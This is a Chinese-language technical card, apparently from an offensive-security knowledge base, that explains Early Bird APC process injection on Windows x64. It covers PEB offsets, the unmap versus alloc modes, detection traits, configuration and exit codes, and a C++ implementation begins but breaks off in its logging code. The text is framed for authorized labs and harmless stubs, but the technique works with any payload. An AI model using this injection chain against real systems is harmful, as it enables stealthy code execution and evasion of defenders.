# Early Bird APC 注入（R-C2X-18）
语言/运行时：C++17（MSVC x64） ｜ 平台与架构：Windows 10/11 x64 原生进程（AMD64；不支持 WOW64/32 位） ｜ 依赖与版本：Windows SDK 10.0.22621、`kernel32.lib`、`ntdll.dll`（`NtQueryInformationProcess`、`NtReadVirtualMemory`、`NtUnmapViewOfSection`、`NtQueueApcThread`）、MSVC 19.3x（VS 2022 17.x 工具集） ｜ 前提与权限：仅已授权的隔离靶场或自有测试虚拟机；`<PAYLOAD_PATH>` 是自备无害测试程序且由本卡以 `CREATE_SUSPENDED` 创建，子进程与本卡同为 x64；不使用 `OpenProcess` 打开既有进程，`CreateProcessW` 返回的进程/主线程句柄具备 `PROCESS_ALL_ACCESS`/`THREAD_ALL_ACCESS`；`<SHELLCODE_FILE>` 仅放自备无害桩（如 `31 C0 C3`） ｜ 动作：`CreateProcessW(CREATE_SUSPENDED, CREATE_UNICODE_ENVIRONMENT)` → `NtQueryInformationProcess(ProcessBasicInformation)` → `NtReadVirtualMemory` 读 `PEB+0x10` 的 `ImageBaseAddress` → `NtUnmapViewOfSection` 或 `VirtualAllocEx` → `WriteProcessMemory` → `VirtualProtectEx(PAGE_EXECUTE_READ)` → `QueueUserAPC`/`NtQueueApcThread` → `ResumeThread` → 等待子进程退出与异常清理 ｜ 占位符：`<PAYLOAD_PATH>`、`<SHELLCODE_FILE>`、`<LOG_LEVEL>`、`<CONFIG_FILE>`（D02 公共项） ｜ 证据状态：文档核对

## 用途与边界

本卡是 R-C2X-18 的完整可编译 C++17 单文件实现，源文件保存为 `EarlyBird注入.cpp`（UTF-8 无 BOM）。程序先以挂起状态创建自备测试程序 `<PAYLOAD_PATH>`，在子进程主线程尚未运行前通过 `NtQueryInformationProcess(ProcessBasicInformation)` 与 `NtReadVirtualMemory` 从 PEB 取回映像基址，再按 `--mode alloc|unmap` 选择 `VirtualAllocEx` 分配或 `NtUnmapViewOfSection` 解映射后重分配，写入 `<SHELLCODE_FILE>` 的自备无害桩，把桩地址排入主线程用户 APC 队列，最后调用 `ResumeThread` 让 APC 在子进程映像入口点之前执行。

配置注入、JSON Lines 日志与退出码沿用 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：命令行参数 > `CSKF_*` 环境变量 > JSON 配置文件字段 > 编译期默认宏；日志写到 `stderr`，退出码 0–4，错误短码取 D02 第 5.2 节取值。卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md) 的「代码卡」一节；注释写法按 [写作规范](../../../../../项目文档/写作规范.md)。

安全边界与约定：

- 子进程由本卡通过 `CreateProcessW` 创建并一直处于挂起状态直到 APC 入队完毕；本卡不调用 `OpenProcess`、不枚举进程、不触碰任何既有第三方进程或系统关键进程（如 `lsass.exe`、`csrss.exe`、`wininit.exe`、`services.exe`、`smss.exe`、`winlogon.exe`、PID 4 的 System）。任何失败分支都由 RAII 守卫对未确认退出的子进程调用 `TerminateProcess`，不留挂起残留。
- `<PAYLOAD_PATH>` 必须是隔离靶场中自备的无害测试程序（D02 第 2.4 节 `<PAYLOAD_PE>`：PE32+ x64、≤64 MiB、不提交二进制），例如自编译的极简控制台程序，只做退出或打印标记；本卡不使用系统自带程序作宿主，也不对第三方软件投毒。程序注入前静态校验 DOS/NT 头与 `IMAGE_FILE_MACHINE_AMD64`（`0x8664`）、PE32+ 可选头魔数（`0x20B`），位数或格式不符即退出 3（`E_VERIFY`），不创建子进程。
- `<SHELLCODE_FILE>` 只放自备无害桩（D02：原始字节文件 1 B–16 MiB，不提交二进制），例如 3 字节 `31 C0 C3`（`xor eax,eax; ret`）或 1 字节 `C3`（`ret`）；桩只返回，不联网、不读写文件、不创建进程或线程。日志只记桩长度，不记字节内容。
- 栈与 ABI 约定：x64 下 `QueueUserAPC` 的 `dwData` 与 `NtQueueApcThread` 的 `ApcArgument1` 都落在 `rcx`，本卡都传远程桩基址，桩入口按 Windows x64 调用约定看到 `rcx = 远程基址`；桩必须位置无关，返回用 `ret`，不能调用 `ExitProcess`（那会连子进程一起结束，无法分辨入口点行为）。APC 返回后 ntdll 继续进程初始化并进入 `<PAYLOAD_PATH>` 的入口点。
- `CREATE_UNICODE_ENVIRONMENT` 配合自建 UTF-16LE 环境块 `CSKF_CHILD_LAB=1\0\0`：给子进程一个确定、精简的环境，避免把本卡进程的 `CSKF_*` 变量（可能含靶场配置）继承进子进程。若自备测试程序依赖 `SystemRoot` 等变量，需自行扩展该环境块（改动点在 `run_inject` 中 `env` 的构造处），并同步核对子进程行为。
- 本卡不提供真实 C2 地址、凭据、密钥、恶意 shellcode 或规避安全软件的能力；`--mode unmap` 属映像替换类分支，仅作调用链对照，不保证子进程在 APC 返回后仍能正常进入原入口点。

## 调用链关键约定与易错点

### `CREATE_SUSPENDED` 与 `CREATE_UNICODE_ENVIRONMENT` 各自的作用

`CREATE_SUSPENDED`（`0x00000004`）让新进程的主线程以挂起计数 1 创建，在 `ResumeThread` 之前不执行任何用户态指令。这是整条链的前提：子进程的内核对象、地址空间、主映像映射与 PEB 已建立，但 ntdll 初始化尚未开始，因此本卡有时间读 PEB、写桩并把 APC 排入主线程队列。`ResumeThread` 的返回值是**此前**的挂起计数（正常为 1；返回 0 表示线程未被挂起，返回 `(DWORD)-1` 表示失败，需 `GetLastError`）；返回大于 1 说明还有外部挂起，线程不会立即运行。

`CREATE_UNICODE_ENVIRONMENT`（`0x00000400`）只说明 `lpEnvironment` 指向 UTF-16LE 环境块；它本身不造成挂起，也不影响 APC 时序。若传入自定义 Unicode 环境块而不设此标志，子进程会按 ANSI 解释环境块，出现环境变量名/值错乱；若 `lpEnvironment = NULL`，则忽略此标志并继承调用者环境。本卡同时提供非空 Unicode 环境块与该标志，并让 `lpCommandLine` 可写（`CreateProcessW` 可能修改命令行缓冲区），`lpApplicationName` 传 `nullptr`，命令行用双引号包住完整路径。

### `NtQueryInformationProcess` 与 x64 结构体偏移

`NtQueryInformationProcess` 的 `ProcessBasicInformation` 信息类为 `0`。x64 原生进程下 `PROCESS_BASIC_INFORMATION` 总计 `0x30`（48）字节，字段布局与偏移如下（本卡在源码中自定义结构并用 `static_assert` 锁死偏移，不依赖 `winternl.h` 的完整定义）：

| 偏移 | 字段 | 类型 | 说明 |
| --- | --- | --- | --- |
| `+0x00` | `ExitStatus` | `LONG` | 进程退出状态；挂起初期通常为 `0x103`（`STATUS_PENDING`） |
| `+0x04` | 对齐填充 | 4 字节 | 使 `PebBaseAddress` 落在 8 字节边界 |
| `+0x08` | `PebBaseAddress` | `PVOID` | 子进程 PEB 的用户态地址，本卡唯一要用的字段 |
| `+0x10` | `AffinityMask` | `ULONG_PTR` | 默认处理器亲和性掩码 |
| `+0x18` | `BasePriority` | `LONG` | 进程基本优先级（`KPRIORITY` 为 `LONG`） |
| `+0x1C` | 对齐填充 | 4 字节 | 对齐到 8 字节 |
| `+0x20` | `UniqueProcessId` | `ULONG_PTR` | 子进程 PID，可与 `PROCESS_INFORMATION.dwProcessId` 对照 |
| `+0x28` | `InheritedFromUniqueProcessId` | `ULONG_PTR` | 父进程 PID，可与本卡 PID 对照 |

`NtQueryInformationProcess` 返回 `NTSTATUS`（`LONG`，`>= 0` 为成功）：`STATUS_SUCCESS`（`0x00000000`）；`STATUS_INFO_LENGTH_MISMATCH`（`0xC0000004`，输出缓冲长度不对）；`STATUS_INVALID_HANDLE`（`0xC0000008`）；`STATUS_ACCESS_DENIED`（`0xC0000022`）。调用后除检查 `NT_SUCCESS` 外，还应核对 `ReturnLength == sizeof(PROCESS_BASIC_INFORMATION)` 与 `PebBaseAddress != nullptr`，防止结构体定义与目标系统不一致时读到错误偏移。

随后用 `NtReadVirtualMemory` 从 `PebBaseAddress + 0x10` 读取 8 字节 `ImageBaseAddress`。x64 的 PEB 前部布局为：`+0x00` `InheritedAddressSpace`（1 B）、`+0x01` `ReadImageFileExecOptions`（1 B）、`+0x02` `BeingDebugged`（1 B）、`+0x03` `BitField`（1 B）、`+0x04` 4 字节填充、`+0x08` `Mutant`（`PVOID`）、**`+0x10` `ImageBaseAddress`（`PVOID`）**、`+0x18` `Ldr`（`PVOID`）。易错点：把 32 位 PEB 的 `+0x08` 偏移套到 x64 上，会读到 `Mutant` 而不是映像基址；或把 `PROCESS_BASIC_INFORMATION` 的 `+0x08` 与 PEB 的 `+0x10` 混淆。`NtReadVirtualMemory` 同样返回 `NTSTATUS`，必须核对 `NumberOfBytesRead == sizeof(ULONG_PTR)` 且 `ImageBaseAddress` 非空、页对齐（`% 0x1000 == 0`）。

### `NtUnmapViewOfSection` 与 `VirtualAllocEx` 的取舍

| 对比项 | `--mode alloc`（默认） | `--mode unmap`（对照） |
| --- | --- | --- |
| 对原映像的处理 | 不解除映射；`VirtualAllocEx(hProcess, nullptr, ...)` 在任意空闲基址分配私有内存 | `NtUnmapViewOfSection(hProcess, ImageBaseAddress)` 解除原 PE 映像，再 `VirtualAllocEx(hProcess, ImageBaseAddress, ...)` 在同一基址重分配；若返回地址不等于 `ImageBaseAddress` 即失败并终止子进程 |
| 内存与模块视图 | 进程模块列表保留主映像，桩在额外的 `MEM_PRIVATE` 可执行页；PEB 的 `ImageBaseAddress` 与磁盘文件一致 | 原主映像不再映射，基址处变为 `MEM_PRIVATE` 可执行页；PEB 的 `ImageBaseAddress` 仍指向该基址，但内存内容已与磁盘文件不一致 |
| 检测特征 | 无 Sysmon 25；基址与磁盘一致，需靠私有可执行页与「创建后立即远程写入」时间线发现 | 命中 Sysmon 25（`ProcessTampering`，典型为 `Image is replaced`）与「映像基址与磁盘文件不一致」；更接近 Process Hollowing（T1055.012） |
| 稳定性 | 加载器不依赖被改写的原映像节，APC 返回后子进程可继续进入原入口点 | 主线程初始化与后续入口点依赖原映像头/导入表；仅写 shellcode 而不重建完整 PE 时，APC 返回后子进程可能崩溃，失败不可原地回滚，只能终止子进程 |
| 适用场景 | 纯 Early Bird APC 执行自备无害桩（本卡默认与推荐路径） | 仅用于对照 `NtUnmapViewOfSection` 调用链与 Sysmon 25 观测；完整 PE 替换属 Process Hollowing，不在本卡范围 |

两条分支写入后都调用 `VirtualProtectEx(PAGE_EXECUTE_READ)` 并取回旧保护，再 `FlushInstructionCache`（失败仅记 `WARN`），然后才排 APC。`--mode unmap` 一旦解映射成功，后续任何失败都不能恢复原映像，RAII 守卫会直接终止子进程。

### 为什么 `ResumeThread` 之前入队 APC 能抢在入口点之前执行

主线程挂起期间，其用户态 APC 队列已可接受排队请求：`QueueUserAPC` 要求线程句柄具备 `THREAD_SET_CONTEXT`，`NtQueueApcThread` 同样要求 `THREAD_SET_CONTEXT`；`CreateProcessW` 返回的 `PROCESS_INFORMATION.hThread` 具备该权限。Microsoft 的 `QueueUserAPC` 文档明确指出：**若在线程开始运行之前为它排队 APC，线程开始时首先调用该 APC 函数**，并依次处理队列中其余 APC。因此把 APC 排入挂起的主线程，再 `ResumeThread`，APC 就会在 ntdll 完成进程初始化、转到 `<PAYLOAD_PATH>` 入口点（`main`/`WinMain`）之前被投递。

主线程初始上下文与此直接相关：挂起时 `RIP` 指向 ntdll 的用户态启动例程（而不是 PE 的 `AddressOfEntryPoint`），`RSP` 由内核初始化。ntdll 在进程初始化过程中调用 `NtTestAlert`（或进入可告警等待）刷新用户态 APC 队列，这是 Early Bird 时序的触发点。本卡**不调用** `GetThreadContext`/`SetThreadContext` 改写 `RIP`；改写挂起线程上下文属于线程执行劫持（T1055.003），是另一条链。`QueueUserAPC` 与 `NtQueueApcThread` 的区别：前者是 Win32 封装，`pfnAPC` 只接收 1 个 `ULONG_PTR` 参数（`dwData`）；后者是原生 API，APC 例程接收 3 个 `PVOID` 参数，且需要自行解析 `ntdll.dll` 导出。两者在 x64 下都把第一个参数放在 `rcx`，因此同一个位置无关桩可同时用于 `--apc queue` 与 `--apc nt`。

### 结构体偏移随版本的核对说明

`PROCESS_BASIC_INFORMATION`（`0x30`）与 PEB `ImageBaseAddress`（`+0x10`）的上述偏移针对 Windows 10/11 x64 原生进程。易变点在于：WOW64 进程使用 32 位 PEB（`ImageBaseAddress` 在 `+0x08`）与不同布局的 `PROCESS_BASIC_INFORMATION32`（`PebBaseAddress` 在 `+0x04`），且 `NtQueueApcThread` 排队 WOW64 APC 需要 `Wow64EncodeApcRoutine`/`RtlQueueApcWow64Thread`；本卡通过 PE 头校验把 WOW64/32 位目标挡在门外。Windows 内部结构体不属稳定 ABI，换系统版本或大版本更新前，应在对应版本用 WinDbg `dt ntdll!_PROCESS_BASIC_INFORMATION`、`dt ntdll!_PEB` 与 `!peb` 重新核对偏移，并在隔离靶场按 D15/D16 回填观测结果；不要把 x64 偏移硬套到 ARM64 或未来版本。

## 配置、占位符与日志

占位符按 D02 第 2 节，只列本卡用到的项。`<PAYLOAD_PATH>` 按交接清单行命名，语义、类型与约束等同 D02 第 2.4 节的 `<PAYLOAD_PE>`；JSON 字段、环境变量与编译宏以 D02 的 `payload_pe` 命名为首选项，同时兼容 `payload_path` 写法，源码四层合并均实现两者。

| 占位符 | 类型与默认值（D02） | JSON 字段 | 环境变量 | 编译期宏 | 命令行参数 | 本卡用途 |
| --- | --- | --- | --- | --- | --- | --- |
| `<PAYLOAD_PATH>`（D02 `<PAYLOAD_PE>`） | path，默认 `./payload/demo.exe`；PE32/PE32+ 自备文件，≤64 MiB，位数与加载器一致；不提交二进制 | `payload_pe`（兼容 `payload_path`） | `CSKF_PAYLOAD_PE`（兼容 `CSKF_PAYLOAD_PATH`） | `CSKF_PAYLOAD_PE_DEFAULT`（兼容 `CSKF_PAYLOAD_PATH_DEFAULT`） | `--payload` | 由本卡以 `CREATE_SUSPENDED` 创建的自备无害测试程序；静态校验 MZ/PE 头、x64 机器类型与 PE32+ 魔数；路径非空且 ≤260 字符 |
| `<SHELLCODE_FILE>` | path，默认 `./payload/shellcode.bin`；原始字节文件 1 B–16 MiB，仅自备测试载荷，不提交二进制 | `shellcode_file` | `CSKF_SHELLCODE_FILE` | `CSKF_SHELLCODE_FILE_DEFAULT` | `--shellcode` | 自备无害桩文件；读取后校验 1 B–16 MiB 与实际读取字节数 |
| `<LOG_LEVEL>` | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | 日志过滤级别，低于该级别的日志不写 |
| `<CONFIG_FILE>` | path，默认 `./cskf.json`；入口路径 `--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT`；显式指定但不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选 JSON 配置；≤1 MiB，UTF-8 无 BOM，顶层须为对象 |

本卡自有程序选项（不是 D02 占位符）：`--mode alloc|unmap`（默认 `alloc`）、`--apc queue|nt`（默认 `queue`）、`--wait-ms 100..600000`（默认 `5000`，等待子进程退出的超时毫秒）、`--selftest`（只校验配置、文件路径、PE 头与桩长度并输出自检日志，不创建子进程、不调用 NT API）、`--help`（打印用法退出 0）。这些选项只从命令行读取，不设环境变量与 JSON 字段。

隔离靶场用的 `cskf.json` 示例（仅本卡字段，合法 JSON；`jq -e . cskf.json >/dev/null` 可校验）：

```json
{
  "payload_pe": "./payload/demo.exe",
  "shellcode_file": "./payload/shellcode.bin",
  "log_level": "INFO"
}
```
条件：仅在隔离靶场的临时目录使用；`payload_pe` 指向自备无害测试程序，`shellcode_file` 指向自备无害桩；不含真实令牌、凭据与主机信息，测试后删除，不提交入库；非 ASCII 路径建议经此 JSON 提供（Windows 命令行与环境变量按 ANSI 代码页传入，可能无法按 UTF-8 解析）。
检测/噪声：读取本文件本身不产生目标侧改动；配置内容不写入日志（`msg` 只含路径、模式、APC 方式与超时），未知字段只记一次计数告警，不打印字段值。

四层注入示例（只在隔离靶场当前会话临时设置，不写入用户级或系统级环境变量）：`CSKF_PAYLOAD_PE=.\payload\demo.exe`、`CSKF_SHELLCODE_FILE=.\payload\shellcode.bin`、`CSKF_LOG_LEVEL=DEBUG`；PowerShell 用 `$env:CSKF_PAYLOAD_PE='.\payload\demo.exe'`，Bash 用 `export CSKF_PAYLOAD_PE=./payload/demo.exe`。编译宏示例 `cl ... /DCSKF_PAYLOAD_PE_DEFAULT=".\payload\demo.exe" /DCSKF_SHELLCODE_FILE_DEFAULT=".\payload\shellcode.bin" /DCSKF_LOG_LEVEL_DEFAULT="INFO"`（Bash 下单引号包住含双引号的宏值）。优先级示例：`--payload <另一路径>` 覆盖 `CSKF_PAYLOAD_PE`，后者覆盖 JSON 的 `payload_pe` 与宏默认值；`--payload ""` 退出 1（`E_ARG`），JSON 中 `payload_pe` 为数字退出 3（`E_VERIFY`）。

日志字段按 D02 第 4 节：`ts`（RFC 3339 UTC 毫秒，带 `Z`）、`level`、`component`（固定 `earlybird`）、`event`、`session_id`（固定空串）、`task_id`（固定空串）、`rc`（0–4）、`msg`（单行 ≤256 字符），可选 `err`、`bytes`、`duration_ms`。事件名：`config.load`、`config.loaded`、`config.unknown`、`payload.loaded`、`shellcode.loaded`、`selftest.begin`、`selftest.log`、`selftest.ok`、`process.created`、`process.create_fail`、`pbi.ok`、`pbi.fail`、`peb.ok`、`peb.fail`、`imagebase.ok`、`imagebase.fail`、`unmap.ok`、`unmap.fail`、`alloc.ok`、`alloc.fail`、`write.ok`、`write.fail`、`protect.ok`、`protect.fail`、`flush.warn`、`apc.queued`、`apc.fail`、`thread.resumed`、`thread.resume_fail`、`child.exited`、`child.wait`、`child.terminated`、`fatal`。

一条虚构的自检与注入流程日志示例（时间戳、PID、线程 ID 与地址为示意值，不是实测输出）：

```jsonl
{"ts":"2026-12-22T08:00:00.123Z","level":"INFO","component":"earlybird","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: mode=alloc apc=queue wait_ms=5000 log_level=INFO payload=./payload/demo.exe"}
{"ts":"2026-12-22T08:00:00.130Z","level":"INFO","component":"earlybird","event":"payload.loaded","session_id":"","task_id":"","rc":0,"msg":"payload PE verified: x64 PE32+","bytes":4096,"duration_ms":1}
{"ts":"2026-12-22T08:00:00.145Z","level":"INFO","component":"earlybird","event":"process.created","session_id":"","task_id":"","rc":0,"msg":"suspended child created: pid=2345 tid=3467 flags=0x404","duration_ms":12}
{"ts":"2026-12-22T08:00:00.148Z","level":"INFO","component":"earlybird","event":"imagebase.ok","session_id":"","task_id":"","rc":0,"msg":"ImageBaseAddress=0x140000000 from PEB+0x10"}
{"ts":"2026-12-22T08:00:00.152Z","level":"INFO","component":"earlybird","event":"protect.ok","session_id":"","task_id":"","rc":0,"msg":"remote protection changed: old=0x4 new=0x20 (PAGE_EXECUTE_READ)"}
{"ts":"2026-12-22T08:00:00.153Z","level":"INFO","component":"earlybird","event":"apc.queued","session_id":"","task_id":"","rc":0,"msg":"user APC queued before resume: api=QueueUserAPC entry=0x1F0000"}
{"ts":"2026-12-22T08:00:00.210Z","level":"INFO","component":"earlybird","event":"child.exited","session_id":"","task_id":"","rc":0,"msg":"child exited: code=0x0"}
```
条件：仅在已授权隔离靶场运行；日志写到 `stderr`，需要留存时由调用方重定向到仅当前用户可读写的受控文件，用完删除，不提交入库；每行一个完整 JSON 对象，可用 `jq -c .` 校验。
检测/噪声：日志是本程序自产记录，不是系统遥测；按 `event`、`level`、`rc`、`err` 过滤。日志不含桩字节内容与凭据，但 `msg` 含子进程 PID/TID、PEB 与远程地址，属于本机操作留痕。

| 退出码 | 短码 | 触发场景（本卡程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | 注入链完成且子进程正常退出（或其入口点自行结束，退出码在 `child.exited` 中报告）；`--help`；`--selftest` 成功 |
| 1 | `E_ARG` | 未知参数、缺值、`--mode` 非 `alloc`/`unmap`、`--apc` 非 `queue`/`nt`、`--wait-ms` 越界或非十进制、路径为空/非法 UTF-8/超过 260 字符、`log_level` 非枚举、显式 `--config` 不存在或不可读、`CreateProcessW` 返回 `ERROR_INVALID_PARAMETER` |
| 1 | `E_NOT_FOUND` | `<PAYLOAD_PATH>` 或 `<SHELLCODE_FILE>` 指向的文件不存在；`CreateProcessW` 返回 `ERROR_FILE_NOT_FOUND`/`ERROR_PATH_NOT_FOUND` |
| 2 | `E_INTERNAL` | `CreateProcessW`/文件读取 I/O 非权限非参数错误；`ntdll.dll` 导出解析失败；`VirtualAllocEx`/`WriteProcessMemory`/`VirtualProtectEx`/`QueueUserAPC`/`ResumeThread` 非权限错误；NT API 非预期 `NTSTATUS`；`WaitForSingleObject` 返回 `WAIT_FAILED`；`--mode unmap` 后 `VirtualAllocEx` 未落在原 `ImageBaseAddress`；未捕获 C++ 异常 |
| 2 | `E_TIMEOUT` | `WaitForSingleObject(hProcess, wait_ms)` 返回 `WAIT_TIMEOUT`：本卡终止自建子进程后退出 |
| 3 | `E_JSON` | 配置文件为空、超过 1 MiB、带 UTF-8 BOM、非 UTF-8、语法错误、重复键、顶层不是对象、对象结束后有多余内容 |
| 3 | `E_VERIFY` | JSON 已知字段类型不符；`<PAYLOAD_PATH>` 非 MZ/PE、非 `IMAGE_FILE_MACHINE_AMD64` 或非 PE32+；`<SHELLCODE_FILE>` 为空或超过 16 MiB；`NtQueryInformationProcess` 返回长度不等于 `0x30`；`PebBaseAddress`/`ImageBaseAddress` 为空或非页对齐；`WriteProcessMemory` 短写 |
| 4 | `E_PERM` | `<PAYLOAD_PATH>`、`<SHELLCODE_FILE>` 或配置文件读取被拒；`CreateProcessW`、`QueueUserAPC`、`NtQueueApcThread` 或 NT API 返回拒绝访问（`ERROR_ACCESS_DENIED`/`STATUS_ACCESS_DENIED`） |

## 代码单元：完整可编译源码

下面一个代码块是完整可编译单元，保存为 `EarlyBird注入.cpp`（UTF-8 无 BOM），只依赖 Windows SDK 的 `windows.h` 与 `kernel32.lib`，不依赖卡内未给出的自定义头文件、脚本或二进制；代码逐段注释了配置合并、严格 JSON 解析、x64 结构体偏移、NTSTATUS 判读、两条内存分支、APC 排队时序与子进程终止守卫。

```cpp
// EarlyBird注入.cpp：R-C2X-18 Early Bird APC 注入（C++17，MSVC x64，Windows 10/11 x64）
// 链路：CreateProcessW(CREATE_SUSPENDED|CREATE_UNICODE_ENVIRONMENT)
//   -> NtQueryInformationProcess(ProcessBasicInformation=0) 取 PebBaseAddress
//   -> NtReadVirtualMemory(PebBaseAddress+0x10) 取 ImageBaseAddress
//   -> [--mode unmap] NtUnmapViewOfSection / [alloc] VirtualAllocEx
//   -> WriteProcessMemory -> VirtualProtectEx(PAGE_EXECUTE_READ) -> FlushInstructionCache
//   -> [--apc queue|nt] QueueUserAPC / NtQueueApcThread（ResumeThread 之前）
//   -> ResumeThread -> WaitForSingleObject -> 读取子进程退出码；异常由 ChildGuard 终止子进程。
// 配置（R-C2X-D02）：命令行 > CSKF_* 环境变量 > JSON > CSKF_*_DEFAULT 编译宏；
// stderr 输出 JSON Lines 日志；退出码 0–4，短码取 D02 第 5.2 节。
// 安全边界：仅已授权隔离靶场/自有测试虚拟机；<PAYLOAD_PATH> 为本卡创建的自备无害 PE32+ x64
// 测试程序，<SHELLCODE_FILE> 为自备无害桩（如 31 C0 C3）；不调用 OpenProcess，不触碰既有进程。
#define WIN32_LEAN_AND_MEAN
#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0A00
#endif
#include <windows.h>
#include <cstddef>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <string>
#include <vector>

#ifndef CSKF_PAYLOAD_PE_DEFAULT
#define CSKF_PAYLOAD_PE_DEFAULT "./payload/demo.exe"  // D02 靶场默认值，不得写真实主机路径
#endif
#ifndef CSKF_SHELLCODE_FILE_DEFAULT
#define CSKF_SHELLCODE_FILE_DEFAULT "./payload/shellcode.bin"
#endif
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"
#endif
namespace {
// D02 第 2.4 节上限：路径 260 字符，配置 1 MiB，PE 64 MiB，shellcode 16 MiB。
constexpr std::size_t kMaxPathChars = 260;
constexpr std::uint64_t kMaxConfigBytes = 1048576ULL;
constexpr std::uint64_t kMaxPayloadBytes = 67108864ULL;
constexpr std::uint64_t kMaxShellcodeBytes = 16777216ULL;
constexpr std::uint32_t kMinWaitMs = 100, kMaxWaitMs = 600000;
constexpr int kProcessBasicInformation = 0;                // ProcessBasicInformation = 0
constexpr ULONG_PTR kPebImageBaseOffset = 0x10;            // x64 PEB 中 ImageBaseAddress 偏移
constexpr ULONG kExpectedPbiSize = 0x30;                   // x64 PBI 总长 48 字节

// x64 PROCESS_BASIC_INFORMATION：自定义结构并用 static_assert 锁死偏移，避免 winternl.h 版本差异。
// +0x00 ExitStatus；+0x04 填充；+0x08 PebBaseAddress；+0x10 AffinityMask；
// +0x18 BasePriority(KPRIORITY=LONG)；+0x1C 填充；+0x20 UniqueProcessId；+0x28 InheritedFromUniqueProcessId。
#pragma pack(push, 8)
struct CskfPbi {
    LONG ExitStatus;                        // +0x00：挂起初期通常为 STATUS_PENDING(0x103)
    ULONG Pad0;                             // +0x04：使 PebBaseAddress 8 字节对齐
    PVOID PebBaseAddress;                   // +0x08：本卡唯一需要的字段
    ULONG_PTR AffinityMask;                 // +0x10
    LONG BasePriority;                      // +0x18
    ULONG Pad1;                             // +0x1C：对齐填充
    ULONG_PTR UniqueProcessId;              // +0x20
    ULONG_PTR InheritedFromUniqueProcessId; // +0x28
};
#pragma pack(pop)
static_assert(offsetof(CskfPbi, PebBaseAddress) == 0x08 &&
              offsetof(CskfPbi, UniqueProcessId) == 0x20 &&
              sizeof(CskfPbi) == 0x30, "x64 PROCESS_BASIC_INFORMATION layout mismatch");

// ntdll 原生 API 使用 NTAPI 调用约定并返回 NTSTATUS（LONG，>=0 表示成功）。
using PfnNtQueryInformationProcess = NTSTATUS(NTAPI*)(HANDLE, int, PVOID, ULONG, PULONG);
using PfnNtReadVirtualMemory = NTSTATUS(NTAPI*)(HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);
using PfnNtUnmapViewOfSection = NTSTATUS(NTAPI*)(HANDLE, PVOID);
using PfnNtQueueApcThread = NTSTATUS(NTAPI*)(HANDLE, void (NTAPI*)(PVOID, PVOID, PVOID),
                                              PVOID, PVOID, PVOID);
constexpr NTSTATUS kStatusSuccess = 0;
constexpr NTSTATUS kStatusInfoLengthMismatch = static_cast<NTSTATUS>(0xC0000004L);
constexpr NTSTATUS kStatusInvalidParameter = static_cast<NTSTATUS>(0xC000000DL);
constexpr NTSTATUS kStatusAccessDenied = static_cast<NTSTATUS>(0xC0000022L);
inline bool NtSuccess(NTSTATUS st) { return st >= 0; }

// ---------- D02 第 4 节日志（stderr，JSON Lines）与错误码分类 ----------
int g_log_level = 1;  // INFO
int level_value(const char* s) {
    if (!std::strcmp(s, "DEBUG")) return 0;
    if (!std::strcmp(s, "INFO")) return 1;
    if (!std::strcmp(s, "WARN")) return 2;
    return !std::strcmp(s, "ERROR") ? 3 : -1;
}
// 仅按 D02 第 4 节输出固定字段；msg 截断到 256 字符，不打印桩字节或凭据。
void emit_log(const char* level, const char* event, int rc, const std::string& msg,
              const std::string& err = "", long long bytes = -1, long long duration_ms = -1) {
    if (level_value(level) < g_log_level) return;
    std::string m = msg.size() > 256 ? msg.substr(0, 256) : msg, esc;
    for (unsigned char c : m) {  // JSON 字符串转义；UTF-8 多字节原样透传
        if (c == '"' || c == '\\') { esc += '\\'; esc += static_cast<char>(c); }
        else if (c == '\n') esc += "\\n"; else if (c == '\r') esc += "\\r";
        else if (c == '\t') esc += "\\t";
        else if (c < 0x20) { char b[8]; std::snprintf(b, sizeof(b), "\\u%04x", c); esc += b; }
        else esc += static_cast<char>(c);
    }
    // FILETIME 自 1601 年起算；减 116444736000000000 个 100ns 得 Unix 毫秒，
    // 再用与 locale 无关的 civil-from-days 算法输出 RFC 3339 UTC 毫秒（带 Z）。
    FILETIME ft{}; GetSystemTimeAsFileTime(&ft);
    ULARGE_INTEGER u{}; u.LowPart = ft.dwLowDateTime; u.HighPart = ft.dwHighDateTime;
    const std::uint64_t ms = (u.QuadPart - 116444736000000000ULL) / 10000ULL;
    const std::int64_t z = static_cast<std::int64_t>(ms / 86400000ULL) - 719468;
    const std::int64_t era = (z >= 0 ? z : z - 146096) / 146097;
    const std::uint64_t doe = static_cast<std::uint64_t>(z - era * 146097);
    const std::uint64_t yoe = (doe - doe / 1460 + doe / 36524 - doe / 146096) / 365;
    const std::uint64_t doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    const std::uint64_t mp = (5 * doy + 2) / 153;
    const std::int64_t mo = static_cast<std::int64_t>(mp) + (mp < 10 ? 3 : -9);
    const std::int64_t yr = static_cast<std::int64_t>(yoe) + era * 400 + (mo <= 2 ? 1 : 0);
    const std::uint64_t rem = ms % 86400000ULL, d = doy - (153 * mp + 2) / 5 + 1;
    char ts[40];
    std::snprintf(ts, sizeof(ts), "%04lld-%02lld-%02lldT%02lld:%02lld:%02lld.%03lluZ",
        static_cast<long long>(yr), static_cast<long long>(mo), static_cast<long long>(d),
        static_cast<long long>(rem / 3600000ULL), static_cast<long long>((rem % 3600000ULL) / 60000ULL),
        static_cast<long long>((rem % 60000ULL) / 1000ULL), static_cast<unsigned long long>(rem % 1000ULL));
    std::string line = std::string("{\"ts\":\"") + ts + "\",\"level\":\"" + level +
        "\",\"component\":\"earlybird\",\"event\":\"" + event +
        "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) +
        ",\"msg\":\"" + esc + "\"";
    if (!err.empty()) line += ",\"err\":\"" + err + "\"";
    if (bytes >= 0) line += ",\"bytes\":" + std::to_string(bytes);
